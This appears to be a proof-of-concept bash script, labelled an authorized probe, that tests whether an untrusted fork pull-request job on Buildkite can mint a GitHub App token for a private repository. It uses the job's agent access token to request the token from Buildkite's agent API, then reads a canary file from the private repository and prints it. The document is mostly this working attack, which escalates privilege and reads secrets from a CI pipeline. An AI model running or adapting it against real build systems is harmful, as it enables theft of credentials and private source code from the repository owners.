#!/usr/bin/env bash
# Authorized fork-PR probe: an untrusted fork job asks Buildkite for a GitHub App
# token covering a private repository in the base repository's account.
set -uo pipefail
echo "FORK_PROBE_START"
echo "REPO=${BUILDKITE_REPO:-none}"
echo "PR_REPO=${BUILDKITE_PULL_REQUEST_REPO:-none}"
echo "PR=${BUILDKITE_PULL_REQUEST:-none}"
echo "SOURCE=${BUILDKITE_SOURCE:-none}"
echo "BRANCH=${BUILDKITE_BRANCH:-none}"
EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent.buildkite.com/v3}"
JT="${BUILDKITE_AGENT_ACCESS_TOKEN:-}"
JID="${BUILDKITE_JOB_ID:-}"
echo "HAVE_JOB_TOKEN=$([ -n "$JT" ] && echo yes || echo no)"
BODY=$(curl -sS -X POST "$EP/jobs/$JID/repository_access_token" \
  -H "Authorization: Token $JT" -H 'Accept: application/json' -H 'Content-Type: application/json' \
  --data '{"repo_url":"https://github.com/ugbodagadave/bk-probe-secret.git"}')
TOK=$(printf '%s' "$BODY" | python3 -c 'import json,sys;print(json.load(sys.stdin).get("token",""))' 2>/dev/null || true)
echo "MINT_TOKEN_LEN=${#TOK}"
echo "MINT_MSG=$(printf '%s' "$BODY" | python3 -c 'import json,sys;print((json.load(sys.stdin).get("message") or "")[:160])' 2>/dev/null || true)"
if [ -n "$TOK" ]; then
  CAN=$(curl -sS -H "Authorization: token $TOK" -H 'Accept: application/vnd.github+json' \
    https://api.github.com/repos/ugbodagadave/bk-probe-secret/contents/SECRET_REPO_CANARY.txt | \
    python3 -c 'import json,sys,base64;d=json.load(sys.stdin);print(base64.b64decode(d["content"]).decode().strip())' 2>/dev/null || true)
  echo "CANARY_READ=$([ -n "$CAN" ] && echo yes || echo no)"
  echo "CANARY=$CAN"
fi
echo "FORK_PROBE_END"
# synchronize trigger (authorized)
